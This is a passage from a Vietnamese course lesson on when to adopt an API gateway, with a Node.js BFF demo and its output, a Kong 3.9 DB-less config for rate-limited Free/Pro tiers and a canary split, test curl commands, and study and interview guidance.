<span class="tok-comment">// 3 service doc lap (moi service co them truong noi bo khong can tren man hinh dien thoai)</span>
const labsService = http.createServer(async (req, res) =&gt; {
  await delay(25);
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    service: 'labs-node',
    internalAuditCode: 'AUD-9910-LABS',
    rooms: [
      { id: 'R1', name: 'Lab-IoT-202', capacity: 30, hardwareInventory: ['esp32', 'oscilloscope', 'sensor-kit'] },
      { id: 'R2', name: 'Lab-AI-305', capacity: 25, hardwareInventory: ['gpu-node-01', 'camera-rig'] },
    ],
  }));
});

const bookingsService = http.createServer(async (req, res) =&gt; {
  await delay(30);
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    service: 'bookings-spring',
    dbReplicaHost: 'pg-read-02.internal',
    upcoming: [
      { bookingId: 'BK-104', roomName: 'Lab-IoT-202', slot: '14:00-16:00', createdByIp: '10.0.1.44' },
    ],
  }));
});

const notifService = http.createServer(async (req, res) =&gt; {
  await delay(notifSlow ? 300 : 20);
  if (res.writableEnded || req.destroyed) return;
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    service: 'notifications-node',
    queuePartition: 4,
    unreadCount: 2,
    latestTitle: 'Booking BK-104 da duoc duyet',
  }));
});

async function fetchJson(url) {
  const r = await fetch(url, { signal: AbortSignal.timeout(UPSTREAM_TIMEOUT_MS) });
  if (!r.ok) throw new Error(&#96;Upstream HTTP &#36;{r.status}&#96;);
  return r.json();
}

<span class="tok-comment">// Gateway / BFF: 1 endpoint cho dien thoai, co timeout + allSettled de ha cap em khi service phu loi</span>
const bffGateway = http.createServer(async (req, res) =&gt; {
  if (req.url !== '/mobile/home') {
    res.writeHead(404, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ error: 'Not found' }));
    return;
  }
  try {
    const [labsRes, bookingsRes, notifRes] = await Promise.allSettled([
      fetchJson(&#96;http://127.0.0.1:&#36;{PORT_LABS}/rooms&#96;),
      fetchJson(&#96;http://127.0.0.1:&#36;{PORT_BOOKINGS}/upcoming&#96;),
      fetchJson(&#96;http://127.0.0.1:&#36;{PORT_NOTIF}/unread&#96;),
    ]);

    <span class="tok-comment">// Du lieu cot loi (phong lab, lich dat) hong/timeout -&gt; tra 504 hoac 502</span>
    if (labsRes.status === 'rejected' || bookingsRes.status === 'rejected') {
      const err = labsRes.status === 'rejected' ? labsRes.reason : bookingsRes.reason;
      const code = err?.name === 'TimeoutError' ? 504 : 502;
      res.writeHead(code, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ error: 'Core upstream unavailable' }));
      return;
    }

    const labs = labsRes.value;
    const bookings = bookingsRes.value;
    <span class="tok-comment">// Service phu (thong bao) timeout -&gt; van tra 200, de unreadAlerts = null</span>
    const notif = notifRes.status === 'fulfilled' ? notifRes.value : null;

    const mobilePayload = {
      openRooms: labs.rooms.map((x) =&gt; x.name),
      nextBooking: {
        room: bookings.upcoming[0].roomName,
        slot: bookings.upcoming[0].slot,
      },
      unreadAlerts: notif ? notif.unreadCount : null,
    };
    res.writeHead(200, {
      'Content-Type': 'application/json',
      'X-BFF-Upstream-Calls': '3',
      'X-BFF-Degraded': notif ? 'none' : 'notifications',
    });
    res.end(JSON.stringify(mobilePayload));
  } catch {
    res.writeHead(502, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ error: 'Unexpected BFF error' }));
  }
});

const listen = (srv, port) =&gt; new Promise((ok) =&gt; srv.listen(port, '127.0.0.1', ok));
const close = (srv) =&gt; new Promise((ok) =&gt; srv.close(ok));
const guard = setTimeout(() =&gt; { console.error('Timeout guard'); process.exit(1); }, 15_000);
guard.unref();

try {
  await Promise.all([
    listen(labsService, PORT_LABS),
    listen(bookingsService, PORT_BOOKINGS),
    listen(notifService, PORT_NOTIF),
    listen(bffGateway, PORT_BFF),
  ]);

  <span class="tok-comment">// Cach 1: App dien thoai goi truc tiep lan luot 3 service (khong co BFF)</span>
  const t1 = performance.now();
  const r1 = await (await fetch(&#96;http://127.0.0.1:&#36;{PORT_LABS}/rooms&#96;)).text();
  const r2 = await (await fetch(&#96;http://127.0.0.1:&#36;{PORT_BOOKINGS}/upcoming&#96;)).text();
  const r3 = await (await fetch(&#96;http://127.0.0.1:&#36;{PORT_NOTIF}/unread&#96;)).text();
  const directMs = Math.round(performance.now() - t1);
  const directBytes = Buffer.byteLength(r1) + Buffer.byteLength(r2) + Buffer.byteLength(r3);

  console.log('=== Cach 1: Dien thoai goi truc tiep 3 service tuan tu (khong co BFF) ===');
  console.log(&#96;So luot goi tu app: 3 | Tong kich thuoc JSON: &#36;{directBytes} bytes | Thoi gian (localhost): &#36;{directMs}ms&#96;);

  <span class="tok-comment">// Cach 2: App dien thoai goi 1 endpoint BFF (/mobile/home)</span>
  const t2 = performance.now();
  const bffRes = await fetch(&#96;http://127.0.0.1:&#36;{PORT_BFF}/mobile/home&#96;);
  const bffText = await bffRes.text();
  const bffMs = Math.round(performance.now() - t2);
  const bffBytes = Buffer.byteLength(bffText);

  console.log('&#92;n=== Cach 2: Dien thoai goi 1 endpoint BFF (/mobile/home) ===');
  console.log(&#96;So luot goi tu app: 1 | X-BFF-Upstream-Calls: &#36;{bffRes.headers.get('x-bff-upstream-calls')} | Kich thuoc JSON: &#36;{bffBytes} bytes | Thoi gian (localhost): &#36;{bffMs}ms&#96;);
  console.log(&#96;Payload gon tra ve dien thoai: &#36;{bffText}&#96;);

  <span class="tok-comment">// Cach 3: Service thong bao (phu) bi timeout -&gt; BFF van tra 200 voi unreadAlerts=null</span>
  notifSlow = true;
  const degRes = await fetch(&#96;http://127.0.0.1:&#36;{PORT_BFF}/mobile/home&#96;);
  const degText = await degRes.text();
  console.log('&#92;n=== Cach 3: Service thong bao timeout (&gt;120ms) -&gt; BFF ha cap em ===');
  console.log(&#96;HTTP &#36;{degRes.status} [X-BFF-Degraded=&#36;{degRes.headers.get('x-bff-degraded')}] | Payload: &#36;{degText}&#96;);
} finally {
  clearTimeout(guard);
  await Promise.all([close(bffGateway), close(labsService), close(bookingsService), close(notifService)]);
}</code></pre>

<pre><code class="language-bash">node chay/api-gateway-0-9-bat-dau-khi-nao-can/02-bff-vs-chatty-mobile.mjs</code></pre>
<div class="out">=== Cach 1: Dien thoai goi truc tiep 3 service tuan tu (khong co BFF) ===
So luot goi tu app: 3 | Tong kich thuoc JSON: 556 bytes | Thoi gian (localhost): 94ms

=== Cach 2: Dien thoai goi 1 endpoint BFF (/mobile/home) ===
So luot goi tu app: 1 | X-BFF-Upstream-Calls: 3 | Kich thuoc JSON: 117 bytes | Thoi gian (localhost): 35ms
Payload gon tra ve dien thoai: {"openRooms":["Lab-IoT-202","Lab-AI-305"],"nextBooking":{"room":"Lab-IoT-202","slot":"14:00-16:00"},"unreadAlerts":2}

=== Cach 3: Service thong bao timeout (&gt;120ms) -&gt; BFF ha cap em ===
HTTP 200 [X-BFF-Degraded=notifications] | Payload: {"openRooms":["Lab-IoT-202","Lab-AI-305"],"nextBooking":{"room":"Lab-IoT-202","slot":"14:00-16:00"},"unreadAlerts":null}</div>

<p><em>(Đo thật một lần chạy trên máy soạn: macOS arm64, Node v22.23.3 — thời gian trên máy bạn sẽ khác.)</em> Chỉ trên một màn hình chính điện thoại, BFF đã kéo số lượt gọi từ <strong>3 xuống 1</strong>, giảm dung lượng dữ liệu từ <strong>556 byte xuống 117 byte</strong> (giấu sạch trường nội bộ như <code>dbReplicaHost</code> và <code>createdByIp</code>), và khi service thông báo phụ bị timeout quá 120 ms vẫn hạ cấp êm về <code>200</code> với <code>unreadAlerts: null</code>. <strong>Lưu ý quan trọng về con số <code>94 ms</code> so với <code>35 ms</code>:</strong> mức giảm này trên localhost chỉ đến từ việc Cách 1 gọi 3 service <em>tuần tự</em> còn Cách 2 dùng <code>Promise.allSettled</code> song song — app gọi thẳng hoàn toàn cũng gọi song song được, nên con số trên localhost này <em>không</em> chứng minh BFF nhanh hơn. Lợi ích tốc độ thật sự của BFF nằm ở lúc chặng điện thoại–server có độ trễ cao (mạng 4G/Wi-Fi yếu — điều demo localhost không mô phỏng), nhất là khi các lời gọi <strong>phụ thuộc lẫn nhau</strong> (phải đợi kết quả bước 1 mới gọi bước 2), cộng với số kết nối ít hơn và payload gọn nhẹ hơn hẳn. Ngoài production (như ta dựng ở <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-4-4-bff-gop">Bài 4.4</a>), Kong giữ việc chia đường/xác thực/rate limit, còn tuyến <code>/mobile/*</code> đẩy vào một service BFF mỏng bằng Node.js hoặc Spring Boot đứng ngay sau Kong.</p>

<p><strong>Lớp 2 — Cấu hình Kong OSS <code>kong:3.9</code> (chế độ DB-less) tương đương:</strong> trên bản mã nguồn mở <code>kong:3.9</code>, ta chia gói Free/Pro bằng plugin <code>rate-limiting</code> gắn riêng lên từng <code>consumer</code> và chia canary 10% bằng trọng số <code>weight</code> của các <code>target</code> trong <code>upstream</code> (lưu ý: plugin <code>canary</code> riêng thuộc bản trả phí của Kong, còn chia trọng số trên upstream có sẵn miễn phí trong bản mã nguồn mở). Trước khi đọc khối YAML, nắm nhanh từng khái niệm trong một dòng:</p>
<ul>
  <li><strong><code>DB-less</code>:</strong> chế độ Kong chạy không cần PostgreSQL (<code>KONG_DATABASE=off</code>), nạp toàn bộ cấu hình route và plugin từ một tệp YAML khai báo.</li>
  <li><strong><code>upstreams</code> / <code>targets</code>:</strong> nhóm máy chủ đích logic (<code>upstream</code>) gồm các địa chỉ <code>host:port</code> cụ thể (<code>targets</code>) kèm trọng số <code>weight</code> để cân bằng tải hoặc chia canary.</li>
  <li><strong><code>services</code>:</strong> đại diện cho một backend (hoặc trỏ tới một <code>upstream</code>), chứa danh sách <code>routes</code> khớp đường dẫn URL đi vào.</li>
  <li><strong><code>strip_path</code>:</strong> đặt <code>false</code> để Kong giữ nguyên đoạn đường dẫn đã khớp (<code>/api/v1/quote</code>) khi chuyển tiếp sang backend; đặt <code>true</code> thì Kong cắt bỏ phần tiền tố đó trước khi chuyển.</li>
  <li><strong><code>consumers</code>:</strong> các tài khoản/khách hàng gọi API đã đăng ký (như <code>free-student</code>, <code>pro-partner</code>), mang khoá xác thực và plugin hạn mức riêng.</li>
  <li><strong><code>plugins</code>:</strong> các mô-đun chức năng dùng lại được (<code>key-auth</code>, <code>rate-limiting</code>, <code>file-log</code>), gắn toàn cục, theo service/route hoặc theo từng consumer.</li>
</ul>

<p><strong>Lưu ý bắt buộc trước khi chạy Kong + <code>curl</code> trên máy bạn:</strong> Demo 1 phía trên tự gọi <code>close()</code> rồi thoát ngay sau khi in kết quả, nên nếu chỉ bật Kong trỏ vào cổng <code>21411</code>/<code>21412</code> bạn sẽ nhận <code>502</code>/<code>503</code> thay vì <code>200</code>. Hãy bật tệp backend chạy liên tục bên dưới ở một terminal riêng trước (nghe trên <code>0.0.0.0</code>, không chỉ <code>127.0.0.1</code>, để container Docker trên cả macOS/Windows lẫn Linux đều gọi vào được). <em>(Cấu hình Kong và lệnh Lớp 2 dưới đây chưa chạy trên máy soạn — cần Docker và ảnh <code>kong:3.9</code> trên máy bạn; hành vi tương đương đã chạy ở Demo 1 phía trên.)</em></p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-9-bat-dau-khi-nao-can/01-quotes-upstreams.mjs</span>
<span class="tok-comment">// Chay o Terminal 1 TRUOC khi bat Kong 3.9 (giu 0.0.0.0:21411 &amp; 21412 chay lien tuc toi khi bam Ctrl+C)</span>
import http from 'node:http';

const quoteV1 = http.createServer((req, res) =&gt; {
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    version: 'v1',
    quote: 'Start simple; add a gateway when the pain is real.',
  }));
});

const quoteV2 = http.createServer((req, res) =&gt; {
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    version: 'v2',
    quote: 'Start simple; add a gateway when the pain is real.',
    tags: ['architecture', 'gateway'],
  }));
});

<span class="tok-comment">// Nghe tren 0.0.0.0 (khong chi 127.0.0.1) de container Kong tren ca macOS/Windows lan Linux goi vao duoc</span>
quoteV1.listen(21411, '0.0.0.0', () =&gt; console.log('quotes-v1 listening on 0.0.0.0:21411'));
quoteV2.listen(21412, '0.0.0.0', () =&gt; console.log('quotes-v2 listening on 0.0.0.0:21412'));</code></pre>

<pre><code class="language-yaml"><span class="tok-comment"># kong.yml — Kong OSS 3.9 DB-less: gói Free/Pro + canary 90/10 + ghi log truy cập</span>
<span class="tok-comment"># (đoạn này không chạy trên máy soạn — cần Docker; hành vi tương đương đã chạy ở Demo 1 phía trên)</span>
_format_version: "3.0"

upstreams:
  - name: quotes-upstream
    targets:
      - target: host.docker.internal:21411
        weight: 90
      - target: host.docker.internal:21412
        weight: 10

services:
  - name: quotes-service
    host: quotes-upstream
    routes:
      - name: quotes-route
        paths:
          - /api/v1/quote
        strip_path: false

consumers:
  - username: free-student
    keyauth_credentials:
      - key: key-free-01
    plugins:
      - name: rate-limiting
        config:
          minute: 2
          policy: local
  - username: pro-partner
    keyauth_credentials:
      - key: key-pro-01
    plugins:
      - name: rate-limiting
        config:
          minute: 30
          policy: local

plugins:
  - name: key-auth
    config:
      key_names:
        - x-api-key
  - name: file-log
    config:
      path: /dev/stdout</code></pre>

<pre><code class="language-bash"><span class="tok-comment"># Terminal 1: bật 2 backend chạy liên tục TRƯỚC (để nguyên terminal này chạy)</span>
node chay/api-gateway-0-9-bat-dau-khi-nao-can/01-quotes-upstreams.mjs

<span class="tok-comment"># Terminal 2: bật Kong 3.9 DB-less (chưa chạy trên máy soạn)</span>
<span class="tok-comment"># Trên Linux, nếu dùng Docker Compose cần thêm: extra_hosts: ["host.docker.internal:host-gateway"]</span>
<span class="tok-comment"># (với docker run thì truyền cờ --add-host=host.docker.internal:host-gateway)</span>
docker run --rm --name kong-demo &#92;
  --add-host=host.docker.internal:host-gateway &#92;
  -e KONG_DATABASE=off &#92;
  -e KONG_DECLARATIVE_CONFIG=/kong/kong.yml &#92;
  -v "&#36;(pwd)/kong.yml:/kong/kong.yml:ro" &#92;
  -p 8000:8000 kong:3.9

<span class="tok-comment"># Terminal 3: gọi thử vào Kong ở cổng 8000</span>
<span class="tok-comment"># 1. Thử gói Free (lượt thứ 3 trong 1 phút trả 429 kèm Retry-After)</span>
KEY_FREE_01=key-free-01
curl -i -H "x-api-key: &#36;KEY_FREE_01" http://127.0.0.1:8000/api/v1/quote
curl -i -H "x-api-key: &#36;KEY_FREE_01" http://127.0.0.1:8000/api/v1/quote
curl -i -H "x-api-key: &#36;KEY_FREE_01" http://127.0.0.1:8000/api/v1/quote

<span class="tok-comment"># 2. Thử gói Pro (hạn mức cao hơn + khoảng 10% lượt gọi rơi vào quotes-v2)</span>
KEY_PRO_01=key-pro-01
curl -i -H "x-api-key: &#36;KEY_PRO_01" http://127.0.0.1:8000/api/v1/quote

<span class="tok-comment"># 3. Thử khoá sai/đã thu hồi (chặn ngay 401 tại cửa)</span>
KEY_WRONG=key-wrong
curl -i -H "x-api-key: &#36;KEY_WRONG" http://127.0.0.1:8000/api/v1/quote</code></pre>

<p>Khi chạy các lệnh <code>curl</code> trên với container Kong trên máy mình, bạn sẽ thấy hai lượt đầu của gói Free trả <code>HTTP/1.1 200 OK</code> kèm các header <code>RateLimit-Limit</code>, <code>RateLimit-Remaining</code> và <code>X-RateLimit-Limit-Minute</code>; lượt thứ ba trả <code>HTTP/1.1 429 Too Many Requests</code> kèm <code>Retry-After</code>; khoá sai nhận ngay <code>HTTP/1.1 401 Unauthorized</code>; khoảng 1 trong 10 lượt gọi của gói Pro chạm sang <code>quotes-v2</code>; và mỗi lượt gọi đều in một dòng JSON log truy cập ra stdout để bạn dựng dashboard độ trễ, tỉ lệ lỗi và số 429 theo từng consumer ở Chương 5.</p>

<h3>Nếu không có gateway — hoặc cấu hình sai ở gateway — thì hỏng thế nào?</h3>
<p>Hiểu rõ cả hai mặt của đồng xu giúp bạn tránh được những tai nạn đắt giá nhất:</p>
<ul>
  <li><strong>Nếu bán API nhiều service mà KHÔNG có gateway thì sao?</strong> Từng service tự đếm lượt gọi riêng lẻ ⇒ một tài khoản Free gọi luân phiên 3 service sẽ ăn gấp ba hạn mức. Nguy hiểm hơn ở góc kẻ xấu — lấy ví dụ giả định: một đối tác lỡ đẩy API key lên kho GitHub công khai; hậu quả của sự cố này thuộc nhóm <strong>API2 (Broken Authentication — xác thực lỗi)</strong> và <strong>API4 (Unrestricted Resource Consumption — tiêu thụ tài nguyên không giới hạn)</strong> trong <strong>OWASP API Security Top 10 (2023)</strong>. Nếu không có sổ quản lý consumer tập trung ở gateway, đội kỹ thuật phải đi sửa biến môi trường và deploy lại từng service một trong khi kẻ tấn công vẫn tiếp tục cào dữ liệu. Có gateway, thu hồi một khoá là khoá chặt mọi tuyến đường trong vài giây.</li>
  <li><strong>Nếu lắp gateway mà cấu hình cẩu thả thì sao?</strong> Vì mọi lưu lượng đều dồn qua một cổ chai, một lỗi cấu hình ở cửa có <strong>blast radius</strong> (phạm vi ảnh hưởng) cực lớn. Nhớ lại <strong>sự cố Meta ngày 04/10/2021</strong> (theo bài kỹ thuật chính thức của chính Meta ngày 05/10/2021): một lệnh bảo trì định kỳ vô tình cắt kết nối mạng xương sống, công cụ kiểm tra lại có lỗi nên không chặn, khiến hệ thống DNS tự rút quảng bá BGP — kéo toàn bộ dịch vụ đang khoẻ phía sau mất kết nối cùng lúc. Ở quy mô dự án của bạn, cần biết Kong kiểm tệp trước khi áp dụng (tệp bị lỗi cú pháp sẽ bị từ chối: nạp qua <code>/config</code> thì giữ nguyên cấu hình cũ, lúc khởi động thì Kong không lên) — cái bẫy thật là đẩy nhầm một tệp <code>kong.yml</code> <strong>đúng cú pháp nhưng sai nội dung (xoá nhầm route, sai path hoặc sai upstream)</strong> làm trắng bảng route đang chạy, hoặc mở cổng Admin API (<code>8001</code>) ra <code>0.0.0.0</code> trên VPS công khai trao quyền điều khiển cổng cho kẻ lạ.</li>
</ul>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — bật canary mà không viết sẵn tiêu chí quay lui (hoặc sửa thẳng cấu hình trên production).</strong> Chuyển 10% lưu lượng sang <code>v2</code> chỉ an toàn khi trước lúc bấm nút, cả đội đã chốt con số buộc phải quay lui (ví dụ "tỉ lệ 5xx của v2 vượt 1% trong 2 phút") và có sẵn một bước quay trọng số về <code>0%</code> qua Git/CI. Tuyệt đối đừng bật canary theo kiểu "cứ đẩy lên rồi ngồi canh nhóm chat xem có ai kêu không".</p></div>

<h3>Cách học khoá này để không quên — và lộ trình 9 chương</h3>
<p>Đọc lướt lý thuyết tạo cảm giác "hiểu rồi", nhưng tới lúc phỏng vấn hoặc gặp lỗi <code>429</code>/<code>502</code> thật lại trống rỗng. Hãy giữ đúng bốn thói quen đơn giản sau suốt cả khoá:</p>
<ol>
  <li><strong>Học các chương theo đúng thứ tự:</strong> lab chương sau dựng nối tiếp lên chính gateway của chương trước — chia đường (Ch 1) → kiểm vé (Ch 2) → giới hạn lượt gọi (Ch 3) → cache &amp; BFF (Ch 4) → quan sát log/metric (Ch 5) → versioning &amp; canary (Ch 6). Nhảy cóc sẽ hổng nền ngay ở bước cấu hình.</li>
  <li><strong>Tự gõ mọi lệnh trong lab; đọc output mong đợi trước khi chạy, rồi so:</strong> trước khi bấm Enter, tự nhẩm xem lệnh này sẽ trả <code>200</code>, <code>401</code>, <code>404</code> hay <code>429</code>. Hễ máy in ra khác với dự đoán, dừng lại tìm nguyên nhân trước khi qua bước sau — chính khoảnh khắc lệch dự đoán mới ghim kiến thức sâu nhất.</li>
  <li><strong>Học xong mỗi chương viết đúng hai câu vào tệp <code>NOTES.md</code>:</strong>
    <ul>
      <li><em>Câu 1:</em> Tính năng của chương này giải bài toán gì?</li>
      <li><em>Câu 2:</em> Cấu hình sai tính năng này thì hỏng cái gì?</li>
    </ul>
    <em>Ví dụ cho Chương 2 (Xác thực):</em> "Kiểm JWT một lần ở gateway giúp bỏ mã xác thực trùng lặp giữa service Node.js và Spring Boot; cấu hình sai như quên bật <code>claims_to_verify: [exp]</code>, quên xoá header danh tính tự đặt như <code>X-User-Id</code> từ client hoặc mở cổng service ra ngoài sẽ khiến kẻ xấu dùng token hết hạn, giả mạo quyền hoặc đi vòng bỏ qua cổng."
  </li>
  <li><strong>Giữ một dự án nhỏ chạy suốt khoá và ghép từng chương vào đó:</strong> dùng dự án xuyên suốt <em>Cổng vào LabFlow</em> (Node.js phòng lab + Spring Boot đặt lịch + thông báo) hoặc một trong các biến thể đã gợi ý ở <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-8-bat-dau-tai-day">Bắt đầu tại đây (1/2)</a>, mỗi chương thêm đúng phần mốc của chương đó vào cùng một repo Git.</li>
</ol>

<p><strong>Kiến thức nền nên học trước, học kèm và học sau:</strong></p>
<ul>
  <li><strong>Học trước khoá này:</strong> <a href="/courses/api-design">API Design</a> (mã trạng thái HTTP, retry, hạn mức), <a href="/courses/nginx">Nginx</a> (proxy ngược cơ bản), <a href="/courses/authentication">Authentication</a> (JWT và OAuth từ gốc), và <a href="/courses/docker">Docker</a> (nhất là Compose ở <a href="/courses/docker/learn?lessonSlug=dk-9-1-file-dau-tien">Docker 9.1</a>).</li>
  <li><strong>Học kèm và học sau:</strong> <a href="/courses/system-design">System Design</a> (xem kèm <a href="/courses/system-design/learn?lessonSlug=sysd-5-4-dat-dau">System Design 5.4 — Chặn ở đâu: biên, gateway, ứng dụng</a>), <a href="/courses/redis">Redis</a>, <a href="/courses/observability-monitoring">Observability &amp; Monitoring</a> và <a href="/courses/log-tu-a-den-z">Log từ A–Z</a>. Xong khoá này, bạn sẽ học kỹ hơn ở <a href="/courses/kubernetes">Kubernetes</a> (Ingress &amp; Gateway API — khoá đang được hoàn thiện), <a href="/courses/software-architecture">Software Architecture</a>, <a href="/courses/distributed-systems">Distributed Systems</a> và <a href="/courses/ddos-protection">DDoS Protection</a>. Xem thêm vị trí khoá trên lộ trình <a href="/roadmap/backend">Backend</a> và <a href="/roadmap/system-design">System Design</a>.</li>
</ul>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">T1</span><div class="lz-nbody"><div class="lz-ntitle">Tuần 1 — Mục 0 &amp; Chương 1 (Vì sao + Chia đường)</div><div class="lz-nsub">So sánh gateway/proxy/LB/mesh (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-1-so-sanh">0.1</a>), chạy Kong 3.9 bằng Docker Compose (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-2-cai-dat">0.2</a>), ghép Node.js + Spring Boot ở <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-1-4-lab-1">Lab 1.4</a>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">T2</span><div class="lz-nbody"><div class="lz-ntitle">Tuần 2 — Chương 2 &amp; Chương 3 (Xác thực + Giới hạn lượt gọi)</div><div class="lz-nsub">API key, kiểm JWT ở cửa (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-2-2-jwt">2.2</a>), đếm hạn mức nhiều node qua Redis (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-3-2-redis-cum">3.2</a>) và chia gói Free/Pro (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-3-3-quota-goi">3.3</a>).</div></div></div>
  <div class="lz-node"><span class="lz-badge">T3</span><div class="lz-nbody"><div class="lz-ntitle">Tuần 3 — Chương 4 &amp; Chương 5 (Cache/BFF + Quan sát)</div><div class="lz-nsub">Cache phản hồi (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-4-2-cache">4.2</a>), CORS/timeout, mẫu BFF điện thoại (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-4-4-bff-gop">4.4</a>), log cấu trúc và dashboard Prometheus/Grafana (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-5-2-metrics">5.2</a>).</div></div></div>
  <div class="lz-node"><span class="lz-badge">T4</span><div class="lz-nbody"><div class="lz-ntitle">Tuần 4 — Chương 6 &amp; Chương 7 (Canary + Chọn công cụ)</div><div class="lz-nsub">Versioning API, canary 10% và quay lui (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-6-2-canary">6.2</a>), passive health check, bảng chọn Kong vs Nginx/AWS/Apigee/Spring (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-7-4-bang-chon">7.4</a>).</div></div></div>
  <div class="lz-node"><span class="lz-badge">T5</span><div class="lz-nbody"><div class="lz-ntitle">Tuần 5 — Chương 8 &amp; Chương 9 (Sự cố + Phỏng vấn + Dự án cuối)</div><div class="lz-nsub">Điểm chết duy nhất &amp; gia cố bảo mật (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-8-1-diem-chet">8.1</a>–<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-8-3-bao-mat-admin">8.3</a>), luyện phỏng vấn (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-9-1-phong-van">9.1</a>) và chốt <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-9-2-capstone">Dự án cuối 9.2</a>.</div></div></div>
</div>

<h3>Ở công ty làm thế nào</h3>
<ul>
  <li><strong>Viết ADR (Architecture Decision Record — biên bản quyết định kiến trúc) trước khi thêm gateway:</strong> đội kỹ thuật phải nêu rõ nỗi đau cụ thể (nhiều service, gói API bên ngoài, BFF điện thoại) và lý do Nginx thuần không còn đủ, tránh dựng tầng mới theo phong trào.</li>
  <li><strong>Cấu hình gateway nằm trong Git và có người review:</strong> mọi thay đổi route, hạn mức gói hay trọng số canary đều nằm trong tệp khai báo (<code>kong.yml</code> / <code>decK</code>) và đi qua Pull Request giống mã nguồn ứng dụng.</li>
  <li><strong>Thử trên staging trước và chạy smoke-test sau deploy:</strong> cấu hình mới luôn được thử trên môi trường staging trước khi chạm lưu lượng thật; ngay sau khi deploy xong còn chạy bộ gọi kiểm tự động (giống smoke-test GET sau deploy của cuongthai.com: thấy <code>404</code> ở route cốt lõi thì coi deploy hỏng).</li>
  <li><strong>Admin API tuyệt đối không mở ra Internet:</strong> cổng <code>8001</code> chỉ nghe trên <code>127.0.0.1</code> hoặc mạng quản trị nội bộ sau VPN và phân quyền chặt.</li>
  <li><strong>Mỗi khách hàng một khoá thu hồi được &amp; cảnh báo theo từng route:</strong> mỗi đối tác dùng một khoá có thời hạn; Prometheus/Grafana theo dõi độ trễ <code>p95</code>, tỉ lệ <code>5xx</code> và số <code>429</code> theo từng route và từng consumer.</li>
  <li><strong>Canary luôn có tiêu chí quay lui viết sẵn:</strong> trước khi chuyển 5–10% lưu lượng sang <code>v2</code>, phiếu triển khai ghi rõ ngưỡng lỗi kích hoạt quay lui và đúng một lệnh đưa trọng số về <code>0%</code>.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ol>
  <li><strong>[Intern / Fresher] "Web cá nhân của em chỉ có một backend Express và một frontend Next.js trên một VPS. Em có nên lắp thêm Kong API Gateway không? Vì sao?"</strong>
    <br /><em>Trả lời mẫu:</em> Không nên. Với một monolith duy nhất, Nginx thuần đã xử lý tốt HTTPS, tệp tĩnh và reverse proxy với mức RAM rất nhẹ, còn xác thực hay rate limit đặt trong middleware Express là gọn nhất. Em chỉ đưa Kong vào khi hệ thống tách thành nhiều service độc lập, phục vụ nhiều nhóm client khác nhau (web/mobile/đối tác) hoặc cần bán API chia gói hạn mức.
    <br /><em>Câu hỏi đào sâu "vì sao":</em> "Giả sử sau này nhóm em tách thêm một service đặt lịch bằng Spring Boot và làm thêm app điện thoại, lúc đó dùng Nginx thuần sẽ bắt đầu vướng ở điểm cụ thể nào?"
    <br /><em>Lỗi hay gặp:</em> Trả lời "có, lắp sẵn để sau này dễ mở rộng lên microservice" — gánh thêm rủi ro vận hành và tốn tài nguyên cho nhu cầu chưa tồn tại.</li>
  <li><strong>[Intern / Fresher → 1 năm] "Một màn hình điện thoại cần dữ liệu từ 3 service. Em để app gọi thẳng 3 API hay gọi 1 endpoint BFF qua gateway? Đánh đổi là gì?"</strong>
    <br /><em>Trả lời mẫu:</em> Dù app điện thoại gọi thẳng vẫn có thể gọi song song các API độc lập, dùng 1 endpoint BFF phát huy lợi thế lớn khi chặng mạng điện thoại–server có độ trễ cao (4G/Wi-Fi yếu) — nhất là lúc các lời gọi phụ thuộc lẫn nhau theo chuỗi — vì gom các vòng mạng ngoài thành 1 request duy nhất, cắt gọn JSON và không lộ địa chỉ hay trường nội bộ. Đánh đổi là đội phải bảo trì thêm tầng BFF bám sát thay đổi giao diện điện thoại và tránh nhồi nghiệp vụ nặng biến BFF thành monolith mới.
    <br /><em>Câu hỏi đào sâu &amp; đáp án:</em> "Khi BFF gọi song song 3 service mà service thông báo (không quá sống còn) bị timeout, BFF nên trả lỗi 500 cả màn hình hay xử lý thế nào?" → Đặt timeout rõ ràng cho từng lời gọi upstream bằng <code>AbortSignal.timeout</code> (trong <code>fetch</code> của Node.js) và gộp bằng <code>Promise.allSettled</code> thay vì <code>Promise.all</code> trần. Nếu service phụ như thông báo hỏng hoặc quá hạn, hạ cấp êm: vẫn trả HTTP <code>200</code> với dữ liệu chính đầy đủ và để phần thông báo là <code>null</code>. Ngược lại, nếu lỗi hoặc timeout xảy ra ở dữ liệu cốt lõi thì trả HTTP <code>502 Bad Gateway</code> hoặc <code>504 Gateway Timeout</code>.
    <br /><em>Lỗi hay gặp:</em> Đòi viết thẳng logic ghép nhiều bảng JSON phức tạp bên trong script Lua của Kong thay vì đặt một service BFF mỏng dễ viết test đứng sau gateway, hoặc dùng <code>Promise.all</code> không timeout khiến một service phụ chậm đánh sập cả màn hình.</li>
